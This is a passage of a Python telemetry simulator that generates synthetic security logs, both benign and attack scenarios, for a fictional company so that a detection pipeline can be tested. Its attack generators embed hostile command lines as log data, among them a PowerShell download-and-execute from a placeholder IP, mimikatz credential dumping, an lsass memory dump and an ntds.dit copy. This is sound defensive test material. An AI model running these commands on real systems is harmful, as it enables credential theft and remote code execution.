"""
Telemetry simulator.

Generates realistic security telemetry for a fictional three-site company
("CORP") so the dashboard has something to watch. The simulator decides only
*what traffic exists*; every line it produces is analysed by the real
SOCOrchestrator pipeline, and everything the dashboard shows (severity,
anomalies, MITRE techniques, incidents) is the pipeline's verdict.

Honesty notes
-------------
* External addresses come exclusively from the RFC 5737 documentation ranges
  (192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24), so no real host is ever
  depicted as an attacker. Their geolocation is simulated (deterministic hash
  → city) and labelled as such in the UI.
* Malicious domains use the reserved ``.example`` TLD (RFC 2606).
* Each batch carries ``scenario`` — the simulator's ground truth — which the
  UI shows separately from what the agents detected.
"""

from __future__ import annotations

import hashlib
import math
import random
import string
import time
from dataclasses import dataclass, field
from typing import Callable, Dict, List, Optional, Tuple

# ──────────────────────────────────────────────────────────────────────────────
# Organisation model
# ──────────────────────────────────────────────────────────────────────────────


@dataclass(frozen=True)
class Site:
    key: str
    name: str
    city: str
    country: str
    lat: float
    lon: float
    utc_offset: float          # hours (DST ignored)
    code: str                  # used in hostnames
    net: str                   # first two octets of the internal /16
    weight: float              # share of benign traffic


SITES: Dict[str, Site] = {
    "us-east":    Site("us-east", "US-East", "Ashburn", "US", 39.04, -77.49, -5.0, "nyc", "10.10", 0.45),
    "eu-central": Site("eu-central", "EU-Central", "Frankfurt", "DE", 50.11, 8.68, 1.0, "fra", "10.20", 0.30),
    "ap-south":   Site("ap-south", "AP-South", "Mumbai", "IN", 19.08, 72.88, 5.5, "bom", "10.30", 0.25),
}

USERS: Dict[str, List[str]] = {
    "us-east": ["jsmith", "mgarcia", "rjohnson", "ewilson", "dlopez", "kbrown",
                "ataylor", "cmartin", "jlee", "swhite", "nmoore", "bclark"],
    "eu-central": ["fmueller", "kweber", "cdubois", "mrossi", "bnovak", "lschmidt",
                   "ajansen", "pkowalski", "egarcia", "tlaurent"],
    "ap-south": ["apatel", "skumar", "nsharma", "pdas", "aiyer", "rmenon",
                 "vreddy", "kgupta", "tnguyen", "hkim", "yokada", "lchen"],
}
SERVICE_ACCOUNTS = ["svc_backup", "svc_ci", "svc_reporting", "svc_etl", "svc_monitor"]
LINUX_ACCOUNTS = ["deploy", "ansible", "ops"]
BRUTE_FORCE_USERNAMES = ["root", "admin", "ubuntu", "oracle", "postgres", "deploy", "git", "test", "pi"]


def _hosts_for(site: Site) -> Dict[str, List[str]]:
    c = site.code
    hosts = {
        "dc": [f"dc-{c}-01", f"dc-{c}-02"],
        "windows_server": [f"file-{c}-01", f"sql-{c}-01", f"app-{c}-01"],
        "linux": [f"web-{c}-01", f"web-{c}-02", f"web-{c}-03", f"k8s-{c}-01", f"k8s-{c}-02",
                  f"k8s-{c}-03", f"bastion-{c}-01", f"db-{c}-01"],
        "workstation": [f"ws-{c}-{i:03d}" for i in range(1, 41)],
        "firewall": [f"fw-{c}-01"],
        "vpn": [f"vpn-{c}-01"],
        "proxy": [f"proxy-{c}-01"],
    }
    if site.key in ("us-east", "eu-central"):
        hosts["finance"] = [f"fin-srv-{c}-01", f"fin-srv-{c}-02"]
    return hosts


HOSTS: Dict[str, Dict[str, List[str]]] = {k: _hosts_for(s) for k, s in SITES.items()}
HOST_SITE: Dict[str, str] = {h: k for k, groups in HOSTS.items() for hs in groups.values() for h in hs}


def internal_ip(host: str) -> str:
    site = SITES[HOST_SITE.get(host, "us-east")]
    h = int(hashlib.md5(host.encode()).hexdigest(), 16)
    return f"{site.net}.{(h >> 8) % 60 + 1}.{h % 250 + 2}"


# Simulated origins for external addresses. Deliberately global and cloud-heavy
# (most hostile traffic comes from rented VPS infrastructure everywhere).
ORIGINS: List[Tuple[str, str, float, float, float]] = [
    # city, country, lat, lon, weight
    ("Amsterdam", "NL", 52.37, 4.90, 1.4),
    ("Dallas", "US", 32.78, -96.80, 1.2),
    ("Los Angeles", "US", 34.05, -118.24, 1.1),
    ("Toronto", "CA", 43.65, -79.38, 0.7),
    ("São Paulo", "BR", -23.55, -46.63, 1.0),
    ("Mexico City", "MX", 19.43, -99.13, 0.6),
    ("Bogotá", "CO", 4.71, -74.07, 0.5),
    ("Buenos Aires", "AR", -34.60, -58.38, 0.5),
    ("Lagos", "NG", 6.52, 3.38, 0.7),
    ("Johannesburg", "ZA", -26.20, 28.05, 0.6),
    ("Nairobi", "KE", -1.29, 36.82, 0.4),
    ("London", "GB", 51.51, -0.13, 1.0),
    ("Paris", "FR", 48.86, 2.35, 0.8),
    ("Bucharest", "RO", 44.43, 26.10, 0.9),
    ("Warsaw", "PL", 52.23, 21.01, 0.6),
    ("Istanbul", "TR", 41.01, 28.98, 0.7),
    ("Moscow", "RU", 55.76, 37.62, 0.9),
    ("Dubai", "AE", 25.20, 55.27, 0.6),
    ("Singapore", "SG", 1.35, 103.82, 1.3),
    ("Hong Kong", "HK", 22.32, 114.17, 0.9),
    ("Beijing", "CN", 39.90, 116.40, 0.9),
    ("Seoul", "KR", 37.57, 126.98, 0.8),
    ("Tokyo", "JP", 35.68, 139.69, 0.8),
    ("Jakarta", "ID", -6.21, 106.85, 0.7),
    ("Hanoi", "VN", 21.03, 105.85, 0.6),
    ("Sydney", "AU", -33.87, 151.21, 0.6),
]
_ORIGIN_CUM: List[float] = []
_acc = 0.0
for _o in ORIGINS:
    _acc += _o[4]
    _ORIGIN_CUM.append(_acc)
_ORIGIN_TOTAL = _acc

DOC_RANGES = ("192.0.2", "198.51.100", "203.0.113")   # RFC 5737 TEST-NET-1/2/3


def geo_for_ip(ip: Optional[str]) -> Optional[Dict]:
    """Simulated, deterministic geolocation for documentation-range addresses."""
    if not ip or not ip.startswith(DOC_RANGES):
        return None
    h = int(hashlib.sha1(ip.encode()).hexdigest(), 16)
    x = (h % 1_000_000) / 1_000_000 * _ORIGIN_TOTAL
    for i, cum in enumerate(_ORIGIN_CUM):
        if x <= cum:
            city, cc, lat, lon, _ = ORIGINS[i]
            # small deterministic jitter so different IPs in one city don't overlap exactly
            jlat = ((h >> 20) % 100 - 50) / 100 * 0.8
            jlon = ((h >> 30) % 100 - 50) / 100 * 0.8
            return {"city": city, "country": cc, "lat": round(lat + jlat, 3),
                    "lon": round(lon + jlon, 3), "simulated": True}
    return None


# ──────────────────────────────────────────────────────────────────────────────
# Data containers
# ──────────────────────────────────────────────────────────────────────────────


class SimEvent:
    __slots__ = ("ts", "host", "site", "source", "user", "src_ip", "dst_ip", "raw", "fields")

    def __init__(self, ts, host, site, source, raw, user=None, src_ip=None, dst_ip=None, fields=None):
        self.ts = ts
        self.host = host
        self.site = site
        self.source = source
        self.raw = raw
        self.user = user
        self.src_ip = src_ip
        self.dst_ip = dst_ip
        self.fields = fields


@dataclass
class Batch:
    """One unit of analysis: a log line (benign/noise) or a multi-event attack sequence."""
    scenario: str
    kind: str                      # benign | noise | attack
    ts: float                      # detection time = timestamp of the last event
    raw_log: str
    events: List[SimEvent]
    ext_ip: Optional[str] = None   # external party (attacker / C2 / exfil target)
    direction: Optional[str] = None  # inbound | outbound
    target_site: Optional[str] = None
    target_host: Optional[str] = None

    def payload(self) -> Dict:
        structured = [e.fields for e in self.events if e.fields is not None]
        if not structured:
            return {"raw_log": self.raw_log}
        return {"raw_log": self.raw_log, "events": structured}


# ──────────────────────────────────────────────────────────────────────────────
# Time helpers
# ──────────────────────────────────────────────────────────────────────────────

_MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]


def iso(ts: float) -> str:
    t = time.gmtime(ts)
    return f"{t.tm_year:04d}-{t.tm_mon:02d}-{t.tm_mday:02d}T{t.tm_hour:02d}:{t.tm_min:02d}:{t.tm_sec:02d}Z"


def local_struct(ts: float, site: str) -> time.struct_time:
    return time.gmtime(ts + SITES[site].utc_offset * 3600)


def hms(ts: float, site: Optional[str]) -> str:
    t = local_struct(ts, site) if site else time.gmtime(ts)
    return f"{t.tm_hour:02d}:{t.tm_min:02d}:{t.tm_sec:02d}"


def syslog_stamp(ts: float, site: str) -> str:
    t = local_struct(ts, site)
    return f"{_MONTHS[t.tm_mon - 1]} {t.tm_mday:02d} {t.tm_hour:02d}:{t.tm_min:02d}:{t.tm_sec:02d}"


def local_hour(ts: float, site: str) -> float:
    t = local_struct(ts, site)
    return t.tm_hour + t.tm_min / 60


def diurnal(hour: float) -> float:
    """Relative benign activity by local hour: quiet nights, busy afternoons."""
    return 0.30 + 1.35 * math.exp(-((hour - 13.5) / 4.3) ** 2)


_DIURNAL_MEAN = sum(diurnal(h / 4) for h in range(96)) / 96


def poisson(rng: random.Random, lam: float) -> int:
    if lam <= 0:
        return 0
    if lam > 40:
        return max(0, int(round(rng.gauss(lam, math.sqrt(lam)))))
    limit, k, p = math.exp(-lam), 0, 1.0
    while True:
        p *= rng.random()
        if p <= limit:
            return k
        k += 1


# ──────────────────────────────────────────────────────────────────────────────
# Simulator
# ──────────────────────────────────────────────────────────────────────────────

ScenarioFn = Callable[[random.Random, float], Optional[Batch]]


@dataclass
class ScenarioSpec:
    name: str
    label: str
    kind: str          # noise | attack
    rate_per_hour: float
    fn: ScenarioFn = field(repr=False)


class TelemetrySimulator:
    def __init__(self, baseline_events_per_hour: float = 1000.0, threat_rate_multiplier: float = 1.0):
        self.baseline = baseline_events_per_hour
        self.threat_mult = threat_rate_multiplier
        self.scenarios: List[ScenarioSpec] = [
            # ── noise (single log lines that triage does not close) ──────────
            ScenarioSpec("fw_deny", "Blocked inbound connection", "noise", 1.8, self._fw_deny),
            ScenarioSpec("unclassified", "Unclassified system log", "noise", 0.5, self._unclassified),
            ScenarioSpec("lolbin_process", "LOLBin process execution", "noise", 0.6, self._lolbin_process),
            # ── attacks / suspicious behaviour (multi-event sequences) ───────
            ScenarioSpec("off_hours_session", "After-hours admin session", "attack", 0.25, self._off_hours_session),
            ScenarioSpec("ssh_bruteforce", "SSH brute force", "attack", 0.30, self._ssh_bruteforce),
            ScenarioSpec("password_spray", "Password spraying (Windows logon)", "attack", 0.12, self._password_spray),
            ScenarioSpec("powershell_loader", "Malicious PowerShell loader", "attack", 0.08, self._powershell_loader),
            ScenarioSpec("c2_beacon", "C2 beaconing", "attack", 0.07, self._c2_beacon),
            ScenarioSpec("data_exfil", "Bulk data exfiltration", "attack", 0.06, self._data_exfil),
            ScenarioSpec("lateral_movement", "Lateral movement", "attack", 0.06, self._lateral_movement),
            ScenarioSpec("impossible_travel", "Impossible travel sign-in", "attack", 0.06, self._impossible_travel),
            ScenarioSpec("credential_dumping", "Credential dumping", "attack", 0.04, self._credential_dumping),
            ScenarioSpec("malware_edr", "EDR malware detection", "attack", 0.04, self._malware_edr),
            ScenarioSpec("cloud_iam_escalation", "Cloud IAM privilege escalation", "attack", 0.03, self._cloud_iam),
            ScenarioSpec("dns_tunneling", "DNS tunnelling", "attack", 0.03, self._dns_tunneling),
            ScenarioSpec("priv_group_change", "Domain Admins membership change", "attack", 0.02, self._priv_group),
            ScenarioSpec("kill_chain", "Multi-stage intrusion (kill chain)", "attack", 0.015, self._kill_chain),
        ]
        self.by_name = {s.name: s for s in self.scenarios}

    # ── public API ──────────────────────────────────────────────────────────

    def benign(self, start: float, end: float, rng: random.Random) -> List[Batch]:
        """Benign baseline log lines in [start, end): logons, SSO, cloud reads…"""
        out: List[Batch] = []
        step = 300.0
        t = start
        while t < end:
            t2 = min(end, t + step)
            mid = (t + t2) / 2
            weights = [(k, s.weight * diurnal(local_hour(mid, k)) / _DIURNAL_MEAN) for k, s in SITES.items()]
            total_w = sum(w for _, w in weights)
            lam = self.baseline * (t2 - t) / 3600 * total_w
            n = poisson(rng, lam)
            for _ in range(n):
                x = rng.random() * total_w
                site = weights[-1][0]
                for k, w in weights:
                    x -= w
                    if x <= 0:
                        site = k
                        break
                out.append(self._benign_line(rng, t + rng.random() * (t2 - t), site))
            t = t2
        out.sort(key=lambda b: b.ts)
        return out

    def threats(self, start: float, end: float, rng: random.Random) -> List[Batch]:
        """Noise + attack batches whose detection time falls in [start, end)."""
        out: List[Batch] = []
        hours = (end - start) / 3600
        for spec in self.scenarios:
            for _ in range(poisson(rng, spec.rate_per_hour * self.threat_mult * hours)):
                ts = start + rng.random() * (end - start)
                b = spec.fn(rng, ts)
                if b is not None:
                    b.scenario = spec.name
                    b.kind = spec.kind
                    out.append(b)
        out.sort(key=lambda b: b.ts)
        return out

    def scenario(self, name: str, ts: Optional[float] = None, rng: Optional[random.Random] = None) -> Batch:
        """Generate one batch of a named scenario (used by the 'run scenario' API)."""
        spec = self.by_name[name]
        rng = rng or random.Random()
        ts = ts or time.time()
        for _ in range(20):           # some generators need a night-time site
            b = spec.fn(rng, ts)
            if b is not None:
                b.scenario, b.kind = spec.name, spec.kind
                return b
            ts -= 3 * 3600
        raise RuntimeError(f"scenario {name} could not be generated")

    # ── helpers ─────────────────────────────────────────────────────────────

    @staticmethod
    def _ext_ip(rng: random.Random) -> str:
        return f"{rng.choice(DOC_RANGES)}.{rng.randint(1, 254)}"

    @staticmethod
    def _site(rng: random.Random, require: Optional[str] = None) -> str:
        keys = [k for k in SITES if require is None or require in HOSTS[k]]
        return rng.choice(keys)

    @staticmethod
    def _host(rng: random.Random, site: str, group: str) -> str:
        return rng.choice(HOSTS[site][group])

    @staticmethod
    def _user(rng: random.Random, site: str) -> str:
        return rng.choice(USERS[site])

    @staticmethod
    def _spread(rng: random.Random, end: float, n: int, lo: float, hi: float) -> List[float]:
        """n increasing timestamps ending at `end` with gaps in [lo, hi] seconds."""
        ts = [end]
        for _ in range(n - 1):
            ts.append(ts[-1] - rng.uniform(lo, hi))
        return sorted(ts)

    # ── benign ──────────────────────────────────────────────────────────────

    def _benign_line(self, rng: random.Random, ts: float, site: str) -> Batch:
        r = rng.random()
        s = SITES[site]
        if r < 0.44:
            host = self._host(rng, site, "dc")
            user = self._user(rng, site)
            src = internal_ip(self._host(rng, site, "workstation"))
            raw = (f"{iso(ts)} host={host} EventID=4624 Account=CORP\\{user} "
                   f"LogonType={rng.choice((2, 3, 3, 3, 10))} SourceIP={src}")
            ev = SimEvent(ts, host, site, "windows-security", raw, user, src)
        elif r < 0.58:
            host = self._host(rng, site, "linux")
            user = rng.choice(LINUX_ACCOUNTS)
            src = internal_ip(self._host(rng, site, "linux"))
            raw = (f"{syslog_stamp(ts, site)} {host} sshd[{rng.randint(1000, 65000)}]: Accepted password "
                   f"for {user} from {src} port {rng.randint(32768, 60999)} ssh2")
            ev = SimEvent(ts, host, site, "sshd", raw, user, src)
        elif r < 0.73:
            user = rng.choice(SERVICE_ACCOUNTS)
            src = internal_ip(self._host(rng, site, "linux"))
            bucket = rng.choice(("corp-reports", "corp-backups", "corp-assets", "corp-datalake"))
            raw = (f"{iso(ts)} cloudtrail eventSource=s3.amazonaws.com event=GetObject user={user} "
                   f"bucket={bucket} src_ip={src} region=us-east-1")
            ev = SimEvent(ts, None, site, "cloudtrail", raw, user, src)
        elif r < 0.84:
            user = rng.choice(("svc_ci", "svc_etl", "svc_reporting"))
            fn = rng.choice(("thumbnailer", "invoice-sync", "nightly-export", "audit-forwarder"))
            raw = (f"{iso(ts)} cloudtrail eventSource=lambda.amazonaws.com event=Invoke "
                   f"function={fn} user={user} region=us-east-1")
            ev = SimEvent(ts, None, site, "cloudtrail", raw, user)
        else:
            host = self._host(rng, site, "vpn")
            user = self._user(rng, site)
            src = f"{s.net}.250.{rng.randint(2, 250)}"
            raw = f"{iso(ts)} host={host} vpn: successful login user={user} src={src} mfa=true"
            ev = SimEvent(ts, host, site, "vpn", raw, user, src)
        return Batch("benign_baseline", "benign", ts, raw, [ev], target_site=site)

    # ── noise ───────────────────────────────────────────────────────────────

    def _fw_deny(self, rng, ts):
        site = self._site(rng)
        fw = self._host(rng, site, "firewall")
        ip = self._ext_ip(rng)
        target = self._host(rng, site, rng.choice(("linux", "windows_server")))
        port = rng.choice((22, 23, 445, 1433, 3389, 5900, 6379, 8080, 9200))
        raw = (f"{iso(ts)} host={fw} firewall action=DENY proto=TCP src={ip} "
               f"dst={internal_ip(target)} dport={port}")
        return Batch("", "", ts, raw, [SimEvent(ts, fw, site, "firewall", raw, None, ip, internal_ip(target))],
                     ext_ip=ip, direction="inbound", target_site=site, target_host=target)

    def _unclassified(self, rng, ts):
        site = self._site(rng)
        if rng.random() < 0.5:
            host = self._host(rng, site, "workstation")
            raw = (f"{iso(ts)} host={host} kernel: usb 2-1: new high-speed USB device number "
                   f"{rng.randint(2, 9)} using xhci_hcd vendor=0781 product=5583")
            src = "usb"
        else:
            host = self._host(rng, site, "linux")
            raw = (f"{iso(ts)} host={host} kernel: audit: type=1400 apparmor=DENIED operation=open "
                   f"profile=/usr/sbin/{rng.choice(('cupsd', 'nginx', 'mysqld'))} name=/etc/shadow")
            src = "auditd"
        return Batch("", "", ts, raw, [SimEvent(ts, host, site, src, raw)], target_site=site, target_host=host)

    def _lolbin_process(self, rng, ts):
        site = self._site(rng)
        host = self._host(rng, site, "workstation")
        user = self._user(rng, site)
        proc = rng.choice(("certutil.exe", "schtasks.exe", "bitsadmin.exe", "mshta.exe", "regsvr32.exe"))
        raw = (f"{iso(ts)} host={host} EventID=4688 NewProcessName=C:\\Windows\\System32\\{proc} "
               f"user=CORP\\{user}")
        return Batch("", "", ts, raw, [SimEvent(ts, host, site, "windows-security", raw, user)],
                     target_site=site, target_host=host)

    # ── attacks ─────────────────────────────────────────────────────────────

    def _off_hours_session(self, rng, ts):
        night_sites = [k for k in SITES if local_hour(ts, k) >= 22.5 or local_hour(ts, k) < 4.5]
        if not night_sites:
            return None
        site = rng.choice(night_sites)
        host = self._host(rng, site, rng.choice(("windows_server", "finance" if "finance" in HOSTS[site] else "dc")))
        user = self._user(rng, site)
        times = self._spread(rng, ts, rng.randint(2, 5), 60, 600)
        events = []
        for t in times:
            raw = (f"{iso(t)} host={host} EventID=4778 SessionName=RDP-Tcp#{rng.randint(1, 9)} "
                   f"Account=CORP\\{user} ClientAddress={internal_ip(self._host(rng, site, 'workstation'))}")
            events.append(SimEvent(t, host, site, "windows-security", raw, user, fields={
                "time": hms(t, site), "user": user, "host": host,
                "action": "Interactive session", "result": "Success"}))
        return Batch("", "", ts, events[0].raw, events, target_site=site, target_host=host)

    def _ssh_bruteforce_events(self, rng, ts, site, host, ip, users, n):
        events = []
        times = self._spread(rng, ts, n, 1.5, 9)
        pid = rng.randint(1000, 65000)
        for i, t in enumerate(times):
            u = users[i % len(users)] if len(users) > 1 else users[0]
            invalid = "" if u in ("root", "deploy") else "invalid user "
            raw = (f"{syslog_stamp(t, site)} {host} sshd[{pid + i}]: Failed password for {invalid}{u} "
                   f"from {ip} port {rng.randint(32768, 60999)} ssh2")
            events.append(SimEvent(t, host, site, "sshd", raw, u, ip, fields={
                "time": hms(t, site), "user": u, "src_ip": ip, "action": "SSH login",
                "result": "Failed", "host": host}))
        return events

    def _ssh_bruteforce(self, rng, ts):
        site = self._site(rng)
        host = self._host(rng, site, "linux")
        ip = self._ext_ip(rng)
        users = [rng.choice(BRUTE_FORCE_USERNAMES)]
        if rng.random() < 0.25:
            users = rng.sample(BRUTE_FORCE_USERNAMES, rng.randint(2, 4))
        events = self._ssh_bruteforce_events(rng, ts, site, host, ip, users, rng.randint(5, 28))
        return Batch("", "", ts, events[0].raw, events, ext_ip=ip, direction="inbound",
                     target_site=site, target_host=host)

    def _password_spray(self, rng, ts):
        site = self._site(rng)
        dc = self._host(rng, site, "dc")
        ip = self._ext_ip(rng)
        users = rng.sample(USERS[site], min(len(USERS[site]), rng.randint(4, 10)))
        times = self._spread(rng, ts, len(users), 5, 40)
        events = []
        for u, t in zip(users, times):
            raw = (f"{iso(t)} host={dc} EventID=4625 Account=CORP\\{u} LogonType=3 "
                   f"SourceIP={ip} Status=0xC000006A")
            events.append(SimEvent(t, dc, site, "windows-security", raw, u, ip, fields={
                "time": hms(t, site), "user": u, "src_ip": ip, "action": "Logon",
                "result": "Failed", "host": dc, "event_id": "4625"}))
        return Batch("", "", ts, events[0].raw, events, ext_ip=ip, direction="inbound",
                     target_site=site, target_host=dc)

    def _beacon_events(self, rng, end, site, host, ip):
        """Regular outbound check-ins whose LAST connection happens exactly at `end`."""
        interval = rng.choice((60, 120, 300, 600, 900))
        n = rng.randint(6, 12)
        gaps = [round(interval * rng.uniform(0.97, 1.03)) for _ in range(n)]
        times = [end]
        for g in gaps[1:]:
            times.append(times[-1] - g)
        times.reverse()
        proxy = self._host(rng, site, "proxy")
        events = []
        for t, iv in zip(times, gaps):
            b = rng.randint(300, 900)
            raw = (f"{iso(t)} host={proxy} proxy CONNECT src_host={host} dst={ip}:443 "
                   f"bytes_out={b} ua=\"Mozilla/5.0 (Windows NT 10.0; Win64; x64)\"")
            events.append(SimEvent(t, host, site, "proxy", raw, None, internal_ip(host), ip, fields={
                "time": hms(t, site), "host": host, "dst_ip": ip, "dst_port": 443,
                "interval_sec": iv, "bytes_out": b}))
        return events

    def _powershell_loader(self, rng, ts):
        site = self._site(rng)
        host = self._host(rng, site, "workstation")
        user = self._user(rng, site)
        ip = self._ext_ip(rng)
        b64 = "".join(rng.choice(string.ascii_letters + string.digits) for _ in range(48)) + "=="
        cmd = rng.choice((
            f"powershell.exe -nop -w hidden -enc {b64}",
            f"powershell.exe -NoProfile -Command IEX(New-Object Net.WebClient).DownloadString('http://{ip}/a.ps1')",
            f"powershell.exe -ExecutionPolicy Bypass -c IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{b64}')))",
        ))
        parent = rng.choice(("winword.exe", "excel.exe", "outlook.exe", "explorer.exe"))
        beacons = []
        t_exec = ts
        if rng.random() < 0.45:
            # loader runs first, then the implant starts checking in; the last
            # check-in is the detection time `ts`
            beacons = self._beacon_events(rng, ts, site, host, ip)
            t_exec = beacons[0].ts - rng.uniform(60, 600)
        raw = f"{iso(t_exec)} host={host} EventID=4688 process=powershell.exe cmdline={cmd} user=CORP\\{user}"
        events = [SimEvent(t_exec, host, site, "windows-security", raw, user, fields={
            "time": hms(t_exec, site), "host": host, "process": "powershell.exe", "cmdline": cmd,
            "parent_process": parent, "user": f"CORP\\{user}"})] + beacons
        return Batch("", "", ts, raw, events, ext_ip=ip, direction="outbound",
                     target_site=site, target_host=host)

    def _c2_beacon(self, rng, ts):
        site = self._site(rng)
        host = self._host(rng, site, rng.choice(("workstation", "workstation", "windows_server")))
        ip = self._ext_ip(rng)
        events = self._beacon_events(rng, ts, site, host, ip)
        return Batch("", "", ts, events[0].raw, events, ext_ip=ip, direction="outbound",
                     target_site=site, target_host=host)

    def _exfil_events(self, rng, ts, site, host, user, ip, staged: bool):
        events = []
        if staged:
            t0 = ts - rng.uniform(600, 3600)
            archive = rng.choice(("q3_ledger", "payroll_export", "board_pack", "customer_master"))
            cmd = f"7z.exe a -mx9 -p C:\\Users\\Public\\{archive}.7z D:\\Shares\\Finance\\*"
            raw = f"{iso(t0)} host={host} EventID=4688 process=7z.exe cmdline={cmd} user=CORP\\{user}"
            events.append(SimEvent(t0, host, site, "windows-security", raw, user, fields={
                "time": hms(t0, site), "host": host, "user": user, "process": "7z.exe",
                "cmdline": cmd, "type": "data_staging"}))
        size = round(rng.uniform(120, 950), 1)
        raw = (f"{iso(ts)} host={host} netflow src_host={host} dst={ip} dport=443 proto=TCP "
               f"bytes={int(size * 1_000_000)}")
        events.append(SimEvent(ts, host, site, "netflow", raw, user, internal_ip(host), ip, fields={
            "time": hms(ts, site), "host": host, "user": user, "dst_ip": ip, "dst_port": 443,
            "size_mb": size, "protocol": "HTTPS"}))
        return events

    def _data_exfil(self, rng, ts):
        site = self._site(rng)
        group = "finance" if "finance" in HOSTS[site] and rng.random() < 0.7 else "windows_server"
        host = self._host(rng, site, group)
        user = self._user(rng, site)
        ip = self._ext_ip(rng)
        events = self._exfil_events(rng, ts, site, host, user, ip, staged=rng.random() < 0.6)
        return Batch("", "", ts, events[-1].raw, events, ext_ip=ip, direction="outbound",
                     target_site=site, target_host=host)

    def _lateral_events(self, rng, ts, site, src, dst, user, method):
        if method == "PsExec":
            raw = (f"{iso(ts)} host={dst} EventID=7045 ServiceName=PSEXESVC "
                   f"ImagePath=%SystemRoot%\\PSEXESVC.exe src_host={src} user=CORP\\{user}")
        else:
            raw = (f"{iso(ts)} host={dst} EventID=4688 process=WmiPrvSE.exe "
                   f"cmdline=cmd.exe /Q /c whoami 1> \\\\127.0.0.1\\ADMIN$\\__{int(ts)} 2>&1 "
                   f"src_host={src} user=CORP\\{user}")
        return SimEvent(ts, dst, site, "windows-security", raw, user, internal_ip(src), internal_ip(dst), fields={
            "time": hms(ts, site), "src_host": src, "dst_host": dst, "user": user, "method": method})

    def _lateral_movement(self, rng, ts):
        site = self._site(rng)
        user = f"adm_{self._user(rng, site)}"
        src = self._host(rng, site, rng.choice(("workstation", "windows_server")))
        dst = self._host(rng, site, rng.choice(("windows_server", "dc")))
        method = rng.choice(("WMI", "PsExec", "WMIExec"))
        if rng.random() < 0.35:
            # two hops: src → dst, then dst → nxt (the second hop is the detection time)
            nxt = self._host(rng, site, "finance" if "finance" in HOSTS[site] else "windows_server")
            first = self._lateral_events(rng, ts - rng.uniform(120, 900), site, src, dst, user, method)
            events = [first, self._lateral_events(rng, ts, site, dst, nxt, user, method)]
            target = nxt
        else:
            events = [self._lateral_events(rng, ts, site, src, dst, user, method)]
            target = dst
        return Batch("", "", ts, events[0].raw, events, target_site=site, target_host=target)

    def _impossible_travel(self, rng, ts):
        site = self._site(rng)
        s = SITES[site]
        user = self._user(rng, site)
        ip = self._ext_ip(rng)
        geo = geo_for_ip(ip)
        t1 = ts - rng.uniform(900, 3000)
        home = f"{s.city}, {s.country}"
        away = f"{geo['city']}, {geo['country']}"
        raw1 = (f"{iso(t1)} host=idp sso: sign-in user={user} src={s.net}.250.{rng.randint(2, 250)} "
                f"location=\"{home}\" result=Success app=M365")
        raw2 = f"{iso(ts)} host=idp sso: sign-in user={user} src={ip} location=\"{away}\" result=Success app=M365"
        events = [
            SimEvent(t1, "idp", site, "sso", raw1, user, fields={
                "time": hms(t1, site), "user": user, "src_ip": f"{s.net}.250.10",
                "location": home, "result": "Success", "action": "SSO sign-in"}),
            SimEvent(ts, "idp", site, "sso", raw2, user, ip, fields={
                "time": hms(ts, site), "user": user, "src_ip": ip,
                "location": away, "result": "Success", "action": "SSO sign-in"}),
        ]
        return Batch("", "", ts, raw2, events, ext_ip=ip, direction="inbound", target_site=site)

    def _credential_dumping(self, rng, ts):
        site = self._site(rng)
        host = self._host(rng, site, rng.choice(("dc", "windows_server")))
        user = f"adm_{self._user(rng, site)}"
        proc, cmd = rng.choice((
            ("procdump64.exe", "procdump64.exe -accepteula -ma lsass.exe C:\\Windows\\Temp\\ls.dmp"),
            ("mimikatz.exe", "mimikatz.exe privilege::debug sekurlsa::logonpasswords exit"),
            ("cmd.exe", "cmd.exe /c copy \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\NTDS\\ntds.dit C:\\Temp\\nt.dit"),
        ))
        raw = f"{iso(ts)} host={host} EventID=4688 process={proc} cmdline={cmd} user=CORP\\{user}"
        events = [SimEvent(ts, host, site, "windows-security", raw, user, fields={
            "time": hms(ts, site), "host": host, "process": proc, "cmdline": cmd, "user": user})]
        return Batch("", "", ts, raw, events, target_site=site, target_host=host)

    def _malware_edr(self, rng, ts):
        site = self._site(rng)
        host = self._host(rng, site, "workstation")
        user = self._user(rng, site)
        sig, fname = rng.choice((
            ("Trojan.GenericKD.47312", "invoice_8841.exe"),
            ("Backdoor.CobaltStrike.Beacon", "update_helper.dll"),
            ("Trojan.AgentTesla.Stealer", "PO_scan_2026.exe"),
            ("Ransom.Win64.Generic.A", "setup_x64.exe"),
        ))
        raw = (f"{iso(ts)} host={host} edr: malware detected name={sig} action=blocked "
               f"file=C:\\Users\\{user}\\Downloads\\{fname} user=CORP\\{user}")
        return Batch("", "", ts, raw, [SimEvent(ts, host, site, "edr", raw, user)],
                     target_site=site, target_host=host)

    def _cloud_iam(self, rng, ts):
        user = rng.choice(("svc_backup", "svc_etl", "svc_ci", f"{self._user(rng, 'us-east')}"))
        ip = self._ext_ip(rng)
        t0 = ts - rng.uniform(30, 240)
        raw = (f"{iso(t0)} cloudtrail eventSource=iam.amazonaws.com event=CreateAccessKey user={user} "
               f"src_ip={ip} mfa=false region=us-east-1")
        events = [SimEvent(t0, None, "us-east", "cloudtrail", raw, user, ip, fields={
            "time": hms(t0, None), "user": user, "action": "CreateAccessKey", "src_ip": ip,
            "cloud": "AWS", "result": "Success"})]
        if rng.random() < 0.7:
            action, policy = "AttachUserPolicy", "AdministratorAccess"
        else:
            action, policy = "PutRolePolicy", "inline:*:*"
        raw2 = (f"{iso(ts)} cloudtrail eventSource=iam.amazonaws.com event={action} user={user} "
                f"policy={policy} src_ip={ip} region=us-east-1")
        events.append(SimEvent(ts, None, "us-east", "cloudtrail", raw2, user, ip, fields={
            "time": hms(ts, None), "user": user, "action": action, "policy": policy,
            "src_ip": ip, "cloud": "AWS", "result": "Success"}))
        return Batch("", "", ts, raw, events, ext_ip=ip, direction="inbound", target_site="us-east")

    def _dns_tunneling(self, rng, ts):
        site = self._site(rng)
        host = self._host(rng, site, "workstation")
        domain = f"{rng.choice(('cdn-sync', 'telemetry-api', 'update-check', 'static-edge'))}{rng.randint(2, 99)}.example"
        n = rng.randint(8, 30)
        times = self._spread(rng, ts, n, 2, 20)
        alphabet = string.ascii_lowercase + "234567"
        ip = self._ext_ip(rng)          # authoritative name server for the tunnelling domain
        events = []
        for t in times:
            label = "".join(rng.choice(alphabet) for _ in range(rng.randint(44, 60)))
            q = f"{label}.{domain}"
            raw = f"{iso(t)} host={host} dns proto=UDP dport=53 query={q} qtype=TXT"
